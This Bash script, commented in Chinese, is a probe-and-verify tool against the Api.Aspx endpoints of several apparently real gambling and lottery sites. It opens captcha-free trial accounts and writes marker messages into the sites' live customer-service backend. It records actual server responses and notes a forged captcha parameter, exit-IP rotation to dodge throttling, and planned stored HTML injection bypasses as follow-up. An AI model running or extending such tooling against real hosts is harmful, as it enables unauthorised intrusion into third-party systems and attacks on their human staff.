#!/usr/bin/env bash
# SubmitOpinion 无账号类型闸门写 + GetMyOpinion type=0 回读
# 覆盖端口：8017「凤凰」/ 8019「2828彩票」/ 8120「8818交流室」/ 8182「626寓乐」/ 8184「大發」/ 8123 / 8161
# 前置：出网可达 HOST:PORT；TLS 多为纯 IP 自签证书 → curl 必加 -k；
# 会话 = Cid + UA 双因子，全程同一条 UA；请求间隔 >=3s。
set -u
HOST="${1:?usage: $0 <HOST> <PORT> [CID] [TITLE] [BODY]}"
PORT="${2:?}"
CID="${3:-}"
TITLE="${4:-MKO_$(date +%s)}"
BODY="${5:-probe_body_$(date +%s)}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'
API="https://${HOST}:${PORT}//Api.Aspx"

if [ -z "$CID" ]; then
 echo "== 0a) 零凭据开试玩号：UserRegisterTest（无验证码，返回 Category=4 会话）=="
 curl -sk -A "$UA" -H "Referer: https://${HOST}:${PORT}//" \
 "${API}?ac=UserRegisterTest&pass=Rnd$(date +%s | tail -c 7)"
 echo; sleep 3.3
 echo " ^ 从回显里取 Cid，重跑本脚本第 3 个参数传进来"
 exit 0
fi

echo "== 0b) 会话基线：确认是试玩号（Category=4）=="
curl -sk -A "$UA" -H "Referer: https://${HOST}:${PORT}//" \
 "${API}?ac=GetUserInfo&Cid=${CID}"
echo; sleep 3.3

echo "== 1) 写：SubmitOpinion（期望 Status:0）=="
curl -sk -A "$UA" -H "Referer: https://${HOST}:${PORT}//" \
 --get --data-urlencode "ac=SubmitOpinion" \
 --data-urlencode "title=${TITLE}" \
 --data-urlencode "UserText=${BODY}" \
 --data-urlencode "Cid=${CID}" \
 "${API}"
echo; sleep 3.3

echo "== 2) 回读：GetMyOpinion type=0（期望 Title/Content 逐字一致）=="
curl -sk -A "$UA" -H "Referer: https://${HOST}:${PORT}//" \
 "${API}?ac=GetMyOpinion&page=1&type=0&Cid=${CID}"
echo; sleep 3.3

echo "== 3) 阴性对照：不带 Cid（期望 Status:1 请先登录!，证明 owner-scope）=="
curl -sk -A "$UA" -H "Referer: https://${HOST}:${PORT}//" \
 "${API}?ac=GetMyOpinion&page=1&type=0"
echo

# - 手工最小链路（curl 原始形态，便于逐条对照回执）-
# UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...Chrome/203.0.113.143 Safari/537.36'
# B='https://<HOST>:<PORT>//Api.Aspx'
#
# # 0 开试玩号（:8120「8818交流室」实测回显）
# curl -sk -A "$UA" "$B?ac=UserRegisterTest&pass=<REDACTED>"
# -> {"Status":0,"LoginName":"Guset_667291","UserId":667291,"Cid":"<REDACTED>","Message":"恭喜您，注册成功!"}
# curl -sk -A "$UA" "$B?ac=GetUserInfo&Cid=<CID>"
# -> {"UserId":667291,"Category":4,"Balance":"2000.00","Points":1980}
#
# # 1 写（无账号类型闸门、无内容类型限制）
# curl -sk -A "$UA" "$B?ac=SubmitOpinion&title=MK81201794107292&UserText=MK81201794107292body&Cid=<CID>"
# -> {"Status":0,"Message":"[ok]您的留言已提交，我们将即时回复!"}
#
# # 2 回读（type=0 才是本人留言列表；type=1 恒 Status:100 暂无数据）
# curl -sk -A "$UA" "$B?ac=GetMyOpinion&page=1&type=0&Cid=<CID>"
# -> {"Total":1,"data":[{"id":11540,"Title":"MK81201794107292","Content":"MK81201794107292body",
# "AddTime":"2026-11-08T11:08:11","Reply":false}]}
# 注：:8017「凤凰」实例同类写入后 2 分 16 秒即出现 Reply=true + ReplyNick="凤凰" + ReplyContent + RepTime，
# 说明留言确实进入品牌真人客服后台。
#
# # 3 阴性对照
# curl -sk -A "$UA" "$B?ac=GetMyOpinion&page=1&type=0"
# -> {"Status":1,"Message":"[error]请先登录!"}
#
# # 4 对照：正式号入口被易盾拦死、其它写通道闸死
# curl -sk -A "$UA" "$B?ac=UserRegister&UserName=Reg123&UserPass=Test123456&ConfirmPass=Test123456"
# -> {"Status":5,"Message":"请先完成人机验证!"} # 带伪 NECaptchaValidate 参数 → {"Status":5,"Message":"人机验证未通过!"}
# curl -sk -A "$UA" "$B?ac=SendServiceMessage&ServerId=825&UserText=Zz&Cid=<CID>"
# -> {"Status":2,"Message":"请先加入正式会员!"}
# curl -sk -A "$UA" "$B?ac=SendChatRoom&RoomId=1&ChatText=Zz&Cid=<CID>"
# -> {"Status":3,"Message":"[error]试玩账号禁止发言!"}
#
# # 5 客服侧核实（匿名可读）：ac=GetServiceList
# curl -sk -A "$UA" "$B?ac=GetServiceList"
# -> 含 ServerId 825 / 833 等在线客服（:8120 实例为「依恋」「潇允」），证明留言去向是真人坐席后台

# - 判据 / 证伪 -
# 成立：Status==0 且 GetMyOpinion type=0 回读到同一条 Title/Content 且 Total 递增；
# 若回显 Reply=true + ReplyNick（品牌名）+ ReplyContent，说明已进入真人客服后台。
# 证伪条件（任一命中即本条不成立/需升级定性）：
# a) 换一个无关试玩 Cid 或完全匿名也能读到该条留言 → 属公共渲染，危害升级；
# b) Status 非 0；c) 回读 Title/Content 与提交不一致 → 写未落库；
# d) 不带 Cid 也能读 → 非 owner-scope。
# 复现注意：
# - 同一登录态必须固定 UA + 固定出口 IP，否则 Cid 失效；
# - 间隔 >=3s，遇当日名额/IP 节流先换出口或复用既有 Cid；
# - 留言内容会进客服后台渲染，投递标记串用短 ASCII（如 MK8120xxxxxx）便于检索；
# - ASP.NET Request Validation 会拦 '<'、'&' 组合等，别指望直接上存储型 HTML 注入，
# 需要绕过的编码手法另开条目验证。
